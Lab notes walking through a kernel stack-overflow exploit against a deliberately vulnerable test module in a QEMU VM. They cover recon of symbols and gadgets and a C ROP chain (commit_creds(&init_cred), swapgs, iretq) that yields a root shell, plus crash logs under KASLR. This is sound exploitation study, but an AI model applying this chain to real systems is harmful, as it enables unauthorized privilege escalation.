# Recon

## On the static vm

all mitigations are compiled in, but we can disable/enable stuff when we run it later

### Understanding the Kernel

readelf to dissasemble the kernel:
``` bash
$ readelf -h vmlinux
ELF Header:
  Magic:   7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00
  Class:                             ELF64
  Data:                              2's complement, little endian
  Version:                           1 (current)
  OS/ABI:                            UNIX - System V
  ABI Version:                       0
  Type:                              EXEC (Executable file)
  Machine:                           Advanced Micro Devices X86-64
  Version:                           0x1
  Entry point address:               0x1000000
  Start of program headers:          64 (bytes into file)
  Start of section headers:          347585304 (bytes into file)
  Flags:                             0x0
  Size of this header:               64 (bytes)
  Size of program headers:           56 (bytes)
  Number of program headers:         5
  Size of section headers:           64 (bytes)
  Number of section headers:         51
  Section header string table index: 50
```

gives you just information about the program and stuff, magic number conferms its elf and its 86-64. can also check symbol headers just to get the general layout of the kernel and offset:

``` bash
$ readelf -S vmlinux
There are 51 section headers, starting at offset 0x14b7bb18:

Section Headers:
  [Nr] Name              Type             Address           Offset
       Size              EntSize          Flags  Link  Info  Align
  [ 0]                   NULL             0000000000000000  00000000
       0000000000000000  0000000000000000           0     0     0
  [ 1] .text             PROGBITS         ffffffff81000000  00200000
       0000000001200000  0000000000000000  AX       0     0     4096
```

This just lists all the section headers, .text (AX-executable) is where runnable kernel code goes. As seen it starts at 0xffffffff81000000 and would go up from there. Offset 0x200000 just says where it is inside the actual file, and algin just is 4096 (1 page) since it has to go on its own page. NULL is just mandatory empty space.

``` bash
  [ 2] .rodata           PROGBITS         ffffffff82200000  01400000
       00000000005f5b56  0000000000000000  WA       0     0     4096
  [13] .data             PROGBITS         ffffffff82a00000  01c00000
       00000000002ad3c0  0000000000000000  WA       0     0     8192
  [36] .bss              NOBITS           ffffffff834a2000  028a2000
       000000000015e000  0000000000000000  WA       0     0     4096
  [37] .brk              NOBITS           ffffffff83600000  028a2000
       0000000000030000  0000000000000000  WA       0     0     1
  [48] .symtab           SYMTAB           0000000000000000  143a8968
       0000000000477768  0000000000000018          49   129069     8
  [49] .strtab           STRTAB           0000000000000000  148200d0
       000000000035b7f2  0000000000000000           0     0     1
  [50] .shstrtab         STRTAB           0000000000000000  14b7b8c2
       0000000000000251  0000000000000000           0     0     1
```

ROdata is just constants and other read only data, while data is writeable global variabes. Bss is zero initialized global variables NOBITS meaning its just reserved, and same idea with berk its just early boot heap thats reserved.

Symtab is what nm reads its the symbol table, and strtab is the string names for symtab. Shstrtab names the sections themselves for readelf.

This is data loaded in for boottime then goes away, nosave is info that goes away at hibernation:

``` bash
  [ 8] __init_rodata     PROGBITS         ffffffff828598c0  01a598c0
       0000000000000030  0000000000000000   A       0     0     32
  [21] .init.text        PROGBITS         ffffffff83229000  02629000
       000000000007d3b1  0000000000000000  AX       0     0     64
  [23] .init.data        PROGBITS         ffffffff832aa000  026aa000
       00000000000a6b08  0000000000000000  WA       0     0     8192
  [35] .data_nosave      PROGBITS         ffffffff834a1000  028a1000
       0000000000001000  0000000000000000  WA       0     0     4
```

Param is the boot parameter table, module version records, and the ex_table/bug_table handle and recover from errors:

``` bash
  [ 9] __param           PROGBITS         ffffffff828598f0  01a598f0
       0000000000005320  0000000000000000   A       0     0     8
  [10] __modver          PROGBITS         ffffffff8285ec10  01a5ec10
       00000000000003f0  0000000000000000  WA       0     0     8
  [11] __ex_table        PROGBITS         ffffffff8285f000  01a5f000
       0000000000003d50  0000000000000000   A       0     0     4
  [14] __bug_table       PROGBITS         ffffffff82cad3c0  01ead3c0
       000000000001f9e0  0000000000000000  WA       0     0     1
```

This one just shows variables to the userspace as read only, and sorts data for the cpu, not exposed during runtime:

``` bash
  [19] .vvar             PROGBITS         ffffffff831fb000  023fb000
       0000000000001000  0000000000000000  WA       0     0     16
  [20] .data..percpu     PROGBITS         0000000000000000  02400000
       000000000002cb28  0000000000000000  WA       0     0     4096
```

Boot time patches and security things:

``` bash
  [22] .altinstr_aux     PROGBITS         ffffffff832a63b1  026a63b1
       0000000000002d6c  0000000000000000  AX       0     0     1
  [25] .parainstructions PROGBITS         ffffffff83350b30  02750b30
       0000000000000f30  0000000000000000   A       0     0     8
  [26] .retpoline_sites  PROGBITS         ffffffff83351a60  02751a60
       00000000000100ec  0000000000000000   A       0     0     1
  [27] .return_sites     PROGBITS         ffffffff83361b50  02761b50
       000000000003fd4c  0000000000000000   A       0     0     1
  [28] .call_sites       PROGBITS         ffffffff833a18a0  027a18a0
       00000000000d83f4  0000000000000000   A       0     0     1
  [29] .ibt_endbr_seal   PROGBITS         ffffffff83479c98  02879c98
       000000000000ce70  0000000000000000   A       0     0     1
  [30] .altinstructions  PROGBITS         ffffffff83486b08  02886b08
       0000000000008260  0000000000000000   A       0     0     1
  [31] .altinstr_re[...] PROGBITS         ffffffff8348ed68  0288ed68
       00000000000020bc  0000000000000000  AX       0     0     1
  [34] .smp_locks        PROGBITS         ffffffff83495000  02895000
       000000000000c000  0000000000000000   A       0     0     4
```

### Finding Kernel Symbols We Care About

nm prints symbols in a file, just grep the compiled kernel to find the symbol addresses:

``` bash
$ nm vmlinux | grep prepare_kernel_cred
ffffffff8283bcb7 r __kstrtabns_prepare_kernel_cred
ffffffff8281fb7f r __kstrtab_prepare_kernel_cred
ffffffff82807448 r __ksymtab_prepare_kernel_cred
ffffffff810bda40 T __pfx_prepare_kernel_cred
ffffffff810bda50 T prepare_kernel_cred

$ nm vmlinux | grep commit_creds
ffffffff810bd790 T commit_creds
ffffffff8281fb3f r __kstrtab_commit_creds
ffffffff8283bcb7 r __kstrtabns_commit_creds
ffffffff827fcfd8 r __ksymtab_commit_creds
ffffffff810bd780 T __pfx_commit_creds

$ nm vmlinux | grep init_cred
ffffffff82a52fa0 D init_cred
ffffffff8283bcb7 r __kstrtabns_rpcauth_init_cred
ffffffff8283bcb7 r __kstrtabns_rpcauth_init_credcache
ffffffff82855396 r __kstrtab_rpcauth_init_cred
ffffffff8285531e r __kstrtab_rpcauth_init_credcache
ffffffff82818ea8 r __ksymtab_rpcauth_init_cred
ffffffff82818eb4 r __ksymtab_rpcauth_init_credcache
ffffffff81d62d90 T __pfx_rpcauth_init_cred
ffffffff81d63130 T __pfx_rpcauth_init_credcache
ffffffff81d62da0 T rpcauth_init_cred
ffffffff81d63140 T rpcauth_init_credcache
```
So now we know prepare_kernel_cred is expected to be at 0xffffffff810bda50 and commit_creds is at 0xffffffff810bd790 and init_cred is at 0xffffffff82a52fa0, the k-- stuff is just exported symbols, as you can see since its not in the .text section and the pfx is just the stuff right before commit_creds and prepare_kernel creds (16 byte/0x10 padding).

Thats in the 0xffffffff81000000-0xffffffff82200000 space which is where .text falls (0x120000 length range for .text). Besides commit_creds, which is in .data, which is a writeable global variable.

### Figuring out the kernel module layout

We need to figure out the spacing for the buffer overflow to figure out where we need to overflow. Lets just dissasemble the whole vuln.ko (objdump -d vuln.ko).

First off, the init of the kernel module compiled into its own special section .init.text... theres 16 bytes of NOP padding, then the real entry at 0x10 of the section. This lets any patching for stuff such as control flow integrity checking to get inserted if needed. Since its nop, this is disabled though. Then it goes into the actual initializing stuff:

endbr64 - mark where indirect calls can end and start going, does nothing if .ibt_endbr_seal isn't loaded in
mov $0x0,%rdi - load first argument ($0x0), the string for printf. compiler puts a placeholder for now
call 20 <init_module+0x10> - this will call a function (decided by loader, we know its printf from writing the module)
mov $0x0,%rdi - load next argument ($0x0), the miscdevice's address, which the compiler doesnt know yet
jmp 2c <_note_14+0x14> - calls misc_register, the <note14> is just jargon but jmp is compiler optimization

``` bash
Disassembly of section .init.text:

0000000000000000 <__pfx_init_module>:
   0:   90                      nop
   1:   90                      nop
   2:   90                      nop
   3:   90                      nop
   4:   90                      nop
   5:   90                      nop
   6:   90                      nop
   7:   90                      nop
   8:   90                      nop
   9:   90                      nop
   a:   90                      nop
   b:   90                      nop
   c:   90                      nop
   d:   90                      nop
   e:   90                      nop
   f:   90                      nop

0000000000000010 <init_module>:
  10:   f3 0f 1e fa             endbr64
  14:   48 c7 c7 00 00 00 00    mov    $0x0,%rdi
  1b:   e8 00 00 00 00          call   20 <init_module+0x10>
  20:   48 c7 c7 00 00 00 00    mov    $0x0,%rdi
  27:   e9 00 00 00 00          jmp    2c <_note_14+0x14>
```

The exit of the kernel module, like the init, compiled into its own special section .exit.text... theres 16 bytes of NOP padding, then the real entry at 0x10 of the section. Then it goes into the actual cleanup stuff:

endbr64 - mark where indirect calls can end and start going, does nothing if .ibt_endbr_seal isn't loaded in
mov $0x0,%rdi - load first argument ($0x0), the address into misc_deregister. compiler doesnt know the address of the device yet so the 0x0 is just a temp placeholder.
call 20 <cleanup+0x10> - this will call a function (decided by loader, we know its misc_deregister from writing the module or objdump -dr)
mov $0x0,%rdi - load next argument ($0x0), the address into the printf
jmp 2c <_note_14+0x14> - calls printk (objdump -dr), the <note14> is just jargon but jmp is compiler optimization

``` bash
Disassembly of section .exit.text:

0000000000000000 <__pfx_cleanup_module>:
   0:   90                      nop
   1:   90                      nop
   2:   90                      nop
   3:   90                      nop
   4:   90                      nop
   5:   90                      nop
   6:   90                      nop
   7:   90                      nop
   8:   90                      nop
   9:   90                      nop
   a:   90                      nop
   b:   90                      nop
   c:   90                      nop
   d:   90                      nop
   e:   90                      nop
   f:   90                      nop

0000000000000010 <cleanup_module>:
  10:   f3 0f 1e fa             endbr64
  14:   48 c7 c7 00 00 00 00    mov    $0x0,%rdi
  1b:   e8 00 00 00 00          call   20 <cleanup_module+0x10>
  20:   48 c7 c7 00 00 00 00    mov    $0x0,%rdi
  27:   e9 00 00 00 00          jmp    2c <_note_14+0x14>
```

Lastly, the money piece is in the buffer overflow, which has the saved nops with the functions copy_here, v_ioctl, and do_overflow:

Copy here works as follows:
cmp $0x7fffffff, %rdx this is a built in copy_from_user check for numbers above INT_MAX
ja 4e <copy_here+0xe> -> jump if above INT_MAX to 0x4e
jmp 4e <copy_here+0xe> -> if that didnt happen youll just jump to copy_from_user 0x4 (objdump -dr)
ud2 -> this is an undefined warning that ja 4e jumped to if the cmp was true
mov %rdx,%rax -> move the copy_from_user return value, rdx, to rax (return)
jmp 58 <copy_here+0x18> -> this goes to x86_return_thunk which is a speculation barrier mitigation that the cpu can patch in if it has it. just uses jmp instead of ret
nopl 0x0(%rax,$rax,1) just an 8 byte nop for alignment padding

do_overflow works as follows, and this is the important one:
first off, a note, something the ELF dissasembly of the kernel had was CONFIG_UNWINDER_ORC compiled. ORC is side tables that allows for the RBP to be freed up as a gp register, so instead of finding the previous frame and return address with RBP. That means that the return pointer won't need an RBP offset of 0x8 to land on the return pointer.
add $0xffffffffffffff80,%rsp -> this puts 128 (signed immediate) and allocates it as a stack frame
mov %rdi,%rdx -> this stashes the incoming argument rdx into rdi for now
xor %eax,%eax -> zero rax
mov $0x10,%ecx -> load 16 into the count register
mov %rsp,%rdi -> copy the stack pointer to the bottom of the 128 bytes
rep stos %rax,%es:(%rdi) -> repeatedly write rax (0s) into memory at rdi, which zeroes the buffer this is a stack protection for zeroing the stack to prevent info leaks
mov %rsp,%rdi -> reload rdi with the stack pointer again
call   40 <copy_here> -> rdi is buffer pointer, rdx is the incoming argument, rsi is the other argument. its just calling the copy_here that we explained above.
sub    $0xffffffffffffff80,%rsp -> release the bufer from rsp
jmp    c5 <do_overflow.isra.0+0x25> -> just return
data16 cs nopw 0x0(%rax,%rax,1) -> alignment nops

with this we can see that all that's on this stack is the 128 byte buffer, then the return address right above it. so we can have 128 bytes of filler, then just land the return address after that to our control.

``` bash
0000000000000040 <copy_here>:
  40:   48 81 fa ff ff ff 7f    cmp    $0x7fffffff,%rdx
  47:   77 05                   ja     4e <copy_here+0xe>
  49:   e9 00 00 00 00          jmp    4e <copy_here+0xe>
  4e:   0f 0b                   ud2
  50:   48 89 d0                mov    %rdx,%rax
  53:   e9 00 00 00 00          jmp    58 <copy_here+0x18>
  58:   0f 1f 84 00 00 00 00    nopl   0x0(%rax,%rax,1)
  5f:   00

00000000000000a0 <do_overflow.isra.0>:
  a0:   48 83 c4 80             add    $0xffffffffffffff80,%rsp
  a4:   48 89 fa                mov    %rdi,%rdx
  a7:   31 c0                   xor    %eax,%eax
  a9:   b9 10 00 00 00          mov    $0x10,%ecx
  ae:   48 89 e7                mov    %rsp,%rdi
  b1:   f3 48 ab                rep stos %rax,%es:(%rdi)
  b4:   48 89 e7                mov    %rsp,%rdi
  b7:   e8 84 ff ff ff          call   40 <copy_here>
  bc:   48 83 ec 80             sub    $0xffffffffffffff80,%rsp
  c0:   e9 00 00 00 00          jmp    c5 <do_overflow.isra.0+0x25>
  c5:   66 66 2e 0f 1f 84 00    data16 cs nopw 0x0(%rax,%rax,1)
```

### Finding a Gadget:

First off, we will need a rop gadget in order to use a .data item to pass into our function:

``` bash
$ ROPgadget --binary ../linux-6.6.63/vmlinux | grep -E ': pop rdi ; ret$'
0xffffffff812a662d : pop rdi ; ret
```

Verifying it:
``` bash
$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/2i 0xffffffff812a662d'pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff812a662d <kern_path_locked+125>:   pop    rdi
   0xffffffff812a662e <kern_path_locked+126>:   rex.WR ret
```

### Verifying our dissasembly for commit_creds and init_cred

Verifying it:
``` bash
$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/2i 0xffffffff810bd790'
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff810bd790 <commit_creds>:   endbr64
   0xffffffff810bd794 <commit_creds+4>: push   r12

$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/2i 0xffffffff82a52fa0'
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff82a52fa0 <init_cred>:      add    al,0x0
   0xffffffff82a52fa2 <init_cred+2>:    add    BYTE PTR [rax],al
```

### First Attempt

For now, I'm just running without SMEP/SMAP enabled.

Now i can code the overflow:
```c
/* payload declares */
unsigned char payload[528];
size_t off = 0;
...
main () {
    show_creds("before ioctl()");

    /* junk in the real buffer */
    memset(payload, 'E', 128);
    off = 128;
    /* load with the addresses, unsigned long casted */
    pointifier(payload, &off, 0xffffffff812a662dUL);
    pointifier(payload, &off, 0xffffffff82a52fa0UL);
    pointifier(payload, &off, 0xffffffff810bd790UL);

    printf("Calling ioctl... Override it into pop rdi; ret;",
           " commit_creds(&init_cred)\n");

    /* call ioctl with our payload, triggering bug */
    int fd = open("/dev/vulndev", O_RDWR);
    req.len = sizeof(payload);
    req.buf = payload;
    ioctl(fd, VULN_OVERFLOW, &req);

    /* hopefully root */
    show_creds("after ioctl()");

    if (geteuid() == 0) {
        printf("rooted! :)\n");
        execl("/bin/sh", "sh", NULL);
    }
    else {
        printf(":( still unprivileged\n");
    }
    return 0;
}
```

Kernel panics definitely not good, based on the stack trace it looks like the following happened

1. there was a page fault at ffffc900001a8000. Thats the stack region we know from above. supervisor wrote in it, but it seemed to be writing to a page that didnt exist.

``` bash
[   12.758433] BUG: unable to handle page fault for address: ffffc900001a8000
[   12.759022] #PF: supervisor write access in kernel mode
[   12.759202] #PF: error_code(0x0002) - not-present page
```

2. following the trace, we got into  doing the overflow, then copy_from_user, then it looks like a fault happened, likely the failure path talked about in the section above.

``` bash
[   12.766144] Call Trace:
[   12.767466]  <TASK>
[   12.767944]  ? __die+0x1e/0x60
[   12.768152]  ? page_fault_oops+0x17f/0x4c0
[   12.768322]  ? search_extable+0x26/0x30
[   12.768435]  ? memset_orig+0x33/0xb0
[   12.768562]  ? search_module_extables+0x14/0x50
[   12.768745]  ? exc_page_fault+0x13f/0x150
[   12.768898]  ? asm_exc_page_fault+0x26/0x30
[   12.769099]  ? memset_orig+0x33/0xb0
[   12.769263]  _copy_from_user+0x60/0x70
[   12.769533]  do_overflow.isra.0+0x1c/0x30 [vuln]
[   12.770429]  kern_path_locked+0x7d/0x110
[   12.770647]  ? __pfx_commit_creds+0x10/0x10
[   12.770855]  </TASK>
[   12.771036] Modules linked in: vuln(O)
[   12.771730] CR2: ffffc900001a8000
[   12.772456] ---[ end trace 0000000000000000 ]---
```

### Second Attempt

So we likely smashed the stack too hard. Readjusting, we only return the buffer to the size of what we add. Trying again with a buffer only the size of what we inject, we got another panic, this time:

``` bash
[   32.843133] BUG: unable to handle page fault for address: 00000000004a5b20
[   32.843396] #PF: supervisor instruction fetch in kernel mode
[   32.843517] #PF: error_code(0x0011) - permissions violation

[   32.847211] Call Trace:
[   32.847957]  <TASK>
[   32.848251]  ? __die+0x1e/0x60
[   32.848514]  ? page_fault_oops+0x17f/0x4c0
[   32.848618]  ? exc_page_fault+0x6b/0x150
[   32.848708]  ? asm_exc_page_fault+0x26/0x30
[   32.848864]  ? __pfx_v_ioctl+0x10/0x10 [vuln]
[   32.849268]  ? __x64_sys_ioctl+0x92/0xd0
[   32.849423]  ? do_syscall_64+0x39/0x90
[   32.849530]  ? entry_SYSCALL_64_after_hwframe+0x78/0xe2
[   32.849678]  </TASK>
[   32.849789] Modules linked in: vuln(O)
[   32.850222] CR2: 00000000004a5b20
[   32.850702] ---[ end trace 0000000000000000 ]---
```

With this it looks like we hit a fault in a small address, likely userspace. The cpu attempted to fatch an instruction in kernelmode from the userspace, which isnt executable, which faulted the kernel. This probably happoned since we hijacked the control flow.

### Third Attempt

That means we need a way to have our kernelspace smoothly hop back to userland.

We will need iretq which is the transition to userspace from kernelspace:
``` bash
$ ROPgadget --binary ../linux-6.6.63/vmlinux | grep -E ': iretq$'
0xffffffff81038e4d : iretq

$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/2i 0xffffffff81038e4d'
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff81038e4d <ati_force_enable_hpet+157>:      rex.WRXB iretq
   0xffffffff81038e4f <ati_force_enable_hpet+159>:      push   rbx
```

Before we call iretq, we need swapgs, which swaps the GS base from kernel to usermode. This prepares the iretq call without confusing the kernel.

This one was ticky to find, but ROPgadget found one with a jmp to a return, which we could see where the unconditional jmp went to

``` bash
$ ROPgadget --binary ../linux-6.6.63/vmlinux | grep swapgs
0xffffffff81ece7d8 : swapgs ; jmp 0xffffffff81edf720

$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/3i 0xffffffff81ece7d8'
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff81ece7d8 <__rdgsbase_inactive+8>:  swapgs
   0xffffffff81ece7db <__rdgsbase_inactive+11>: jmp    0xffffffff81edf720 <__x86_return_thunk>
   0xffffffff81ece7e0 <__pfx___wrgsbase_inactive>:      nop

$ gdb ../linux-6.6.63/vmlinux -batch -ex 'x/10i 0xffffffff81edf720'
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
   0xffffffff81edf720 <__x86_return_thunk>:     ret
```

So now we knmow we need the gadgets: 0xffffffff81ece7d8 (swapgs; jmp <ret>;) and 0xffffffff81038e4d (iretq). Attemting this with the revised version, we will override the control flow to our closing function:

``` c
/* function to return to once cf is hijacked */
static void get_shell(void)
{
    /* hopefully root */
    show_creds("after ioctl()");

    if (geteuid() == 0) {
        printf("rooted! :)\n");
        execl("/bin/sh", "sh", NULL);
    }
    else {
        printf(":( still unprivileged\n");
    }

}

/* formatter for 64 bit addrs */
static void pointifier(unsigned char *buff, size_t *off, uint64_t v)
{
    /* write in little endian/native order */
    memcpy(buff + *off, &v, 8);
    *off += 8;
}

int main(void)
{
    save_state();
    show_creds("before ioctl()");

    /* junk in the real buffer */
    memset(payload, 'E', 128);
    off = 128;
    /* load with the addresses, unsigned long casted */
    pointifier(payload, &off, 0xffffffff812a662dUL); /* pop rdi; ret; */
    pointifier(payload, &off, 0xffffffff82a52fa0UL); /* init_cred */
    pointifier(payload, &off, 0xffffffff810bd790UL); /* commit_creds */
    pointifier(payload, &off, 0xffffffff81ece7d8UL); /* swapgs; jmp <ret>; */
    pointifier(payload, &off, 0xffffffff81038e4dUL); /* iretq */
    /* restore userspace state by calling our new closeout */
    pointifier(payload, &off, (uint64_t)get_shell);  /* RIP */
    pointifier(payload, &off, user_cs); /* CS */
    pointifier(payload, &off, user_rflags); /* RFLAGS */
    pointifier(payload, &off, user_rsp); /* RSP */
    pointifier(payload, &off, user_ss); /* SS */

    printf("Calling ioctl... Override it into pop rdi; ret;"
           " commit_creds(&init_cred), then returning to userland\n");

    /* call ioctl with our payload, triggering bug */
    int fd = open("/dev/vulndev", O_RDWR);
    if (fd == -1) {
        printf("you broke something :(\n");
        return 1;
    }
    req.len = off;
    req.buf = payload;
    ioctl(fd, VULN_OVERFLOW, &req);
```

And, as for the results:

``` bash
/mnt/shared $ ./rop_code
[before ioctl()] uid=1000 euid=1000  gid=1000 egid=1000
Calling ioctl... Override it into pop rdi; ret; commit_creds(&init_cred), then returd
[after ioctl()] uid=0 euid=0  gid=0 egid=0
rooted! :)
sh: can't access tty; job control turned off
/mnt/shared # 
```

Rooted and with a shell. But thats with no security mitigations exabled... What about with NX mitigations?

``` bash
rop_code    rop_code.c
/mnt/shared $ ./rop_code
[before ioctl()] uid=1000 euid=1000  gid=1000 egid=1000
Calling ioctl... Override it into pop rdi; ret; commit_creds(&init_cred), then returning to userland
[after ioctl()] uid=0 euid=0  gid=0 egid=0
rooted! :)
sh: can't access tty; job control turned off
/mnt/shared # 

```

What about with KALSR?
``` bash
rop_code    rop_code.c
/mnt/shared $ ./rop_code
[before ioctl()] uid=1000 euid=1000  gid=1000 egid=1000
Calling ioctl... Override it into pop rdi; ret; commit_creds(&init_cred), then returning to userland
[   13.247180] BUG: unable to handle page fault for address: ffffffff812a662d
[   13.247517] #PF: supervisor instruction fetch in kernel mode
[   13.247628] #PF: error_code(0x0010) - not-present page
[   13.247829] PGD e231067 P4D e231067 PUD e232063 PMD 0 
[   13.248242] Oops: 0010 [#1] PREEMPT SMP NOPTI
[   13.248597] CPU: 0 PID: 60 Comm: rop_code Tainted: G           O       6.6.63 #1
[   13.248795] Hardware name: QEMU Standard PC (i440FX + PIIX, 1996), BIOS 1.16.3-debian-1.16.3-2 04/01/2014
[   13.249191] RIP: 0010:0xffffffff812a662d
[   13.249937] Code: Unable to access opcode bytes at 0xffffffff812a6603.
[   13.250118] RSP: 0018:ffff91b1c01a7ee0 EFLAGS: 00010287
[   13.250283] RAX: 0000000000000000 RBX: 0000000000000003 RCX: 0000000000000000
[   13.250447] RDX: 00000000000000d0 RSI: 00000000004a5c30 RDI: ffff91b1c01a7f28
[   13.250612] RBP: ffff8c8e41b6ce00 R08: ffff91b1c01a7e58 R09: 0000000000000000
[   13.250783] R10: ffff91b1c01a7ee8 R11: 0000000000000000 R12: 0000000040105601
[   13.250978] R13: 00000000004a5b40 R14: ffff8c8e41b6ce00 R15: 0000000000000000
[   13.251192] FS:  0000000026a463c0(0000) GS:ffff8c8e4f800000(0000) knlGS:0000000000000000
[   13.251394] CS:  0010 DS: 0000 ES: 0000 CR0: 0000000080050033
[   13.251537] CR2: ffffffff812a6603 CR3: 0000000001a70000 CR4: 00000000003006f0
[   13.251832] Call Trace:
[   13.252541]  <TASK>
[   13.252836]  ? __die+0x1e/0x60
[   13.253055]  ? page_fault_oops+0x17f/0x4c0
[   13.253162]  ? search_extable+0x26/0x30
[   13.253259]  ? search_module_extables+0x14/0x50
[   13.253366]  ? exc_page_fault+0x13f/0x150
[   13.253460]  ? asm_exc_page_fault+0x26/0x30
[   13.253594]  ? do_syscall_64+0x39/0x90
[   13.253687]  ? entry_SYSCALL_64_after_hwframe+0x78/0xe2
[   13.253848]  </TASK>
[   13.253944] Modules linked in: vuln(O)
[   13.254350] CR2: ffffffff812a662d
[   13.254761] ---[ end trace 0000000000000000 ]---
[   13.254890] RIP: 0010:0xffffffff812a662d
[   13.254970] Code: Unable to access opcode bytes at 0xffffffff812a6603.
[   13.255086] RSP: 0018:ffff91b1c01a7ee0 EFLAGS: 00010287
[   13.255164] RAX: 0000000000000000 RBX: 0000000000000003 RCX: 0000000000000000
[   13.255287] RDX: 00000000000000d0 RSI: 00000000004a5c30 RDI: ffff91b1c01a7f28
[   13.255433] RBP: ffff8c8e41b6ce00 R08: ffff91b1c01a7e58 R09: 0000000000000000
[   13.255577] R10: ffff91b1c01a7ee8 R11: 0000000000000000 R12: 0000000040105601
[   13.255731] R13: 00000000004a5b40 R14: ffff8c8e41b6ce00 R15: 0000000000000000
[   13.255897] FS:  0000000026a463c0(0000) GS:ffff8c8e4f800000(0000) knlGS:0000000000000000
[   13.256071] CS:  0010 DS: 0000 ES: 0000 CR0: 0000000080050033
[   13.256198] CR2: ffffffff812a6603 CR3: 0000000001a70000 CR4: 00000000003006f0
[   13.256487] Kernel panic - not syncing: Fatal exception
[   13.257057] Kernel Offset: 0x1a400000 from 0xffffffff81000000 (relocation range: 0xffffffff80000000-0xffffffffbfffffff)
```
That killed the box, since we tried to access bytes at a location that doesnt exist.
